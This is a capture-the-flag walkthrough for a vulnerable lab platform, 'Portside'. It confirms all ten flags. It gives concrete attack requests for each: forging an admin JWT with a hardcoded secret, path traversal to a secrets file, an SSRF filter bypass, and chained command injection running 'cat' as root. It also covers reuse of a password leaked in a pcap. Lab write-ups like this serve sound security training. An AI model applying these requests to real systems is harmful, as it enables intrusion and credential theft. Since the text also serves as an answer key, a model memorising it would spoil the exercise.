# Portside — live-platform walkthrough

No bugs found — all 10 flags confirmed end to end. One observation
(not a bug): the diag API's `/run` command injection already executes
as `root`, so the `dockworker` SSH-style credential disclosed via the
pcap (flag 8) isn't strictly required to reach flag 9 — root can read
that file directly too. Used it anyway via `su dockworker` to exercise
the intended credential-reuse step for real.

**Flag 1** — HTML comment on `/docs`.

**Flag 2** — hit `/manifest/notanumber` (non-integer path param);
Werkzeug's debug-mode traceback discloses the handler's own source,
including the flag left in a trailing comment.

**Flag 3** — `GET /guest-token`, base64-decode the JWT payload (no
cracking needed, it's right there in `note`).

**Flag 4** — forge an admin JWT: `JWT_SECRET = "letmein"`.
```
python3 -c "import jwt; print(jwt.encode({'role':'admin'}, 'letmein', algorithm='HS256'))"
curl -H "Authorization: Bearer <token>" http://<host>:<port>/admin/dashboard
```

**Flag 5** — path traversal: `GET /reports?file=../config/secrets.txt`
(also discloses `INTERNAL_API_TOKEN=diag-9f3a-internal`, needed below).

**Flag 6** — SSRF: `/preview`'s `localhost` substring filter doesn't
catch `127.0.0.1`. `GET /preview?url=http://127.0.0.1:5001/status`
reaches the never-published internal diagnostics API.

**Flag 7** — chain the SSRF with the leaked token into real OS command
injection: `GET /preview?url=http://127.0.0.1:5001/run?token=diag-9f3a-internal%26cmd=cat+/opt/portside/flag7.txt`.

**Flag 8** — download `/incident-capture.pcap` (admin JWT required),
inspect it (plaintext HTTP POST body) — discloses `dockworker`'s real
password `H@rb0rNight92` alongside the flag.

**Flags 9/10** — via the same `/run` RCE (which runs as root): read
`/root/flag10.txt` directly, and `/home/dockworker/flag9.txt` either
directly or via `su dockworker` with the pcap-leaked password.

All 10 values cross-checked against the platform's HMAC formula —
exact match for every flag.
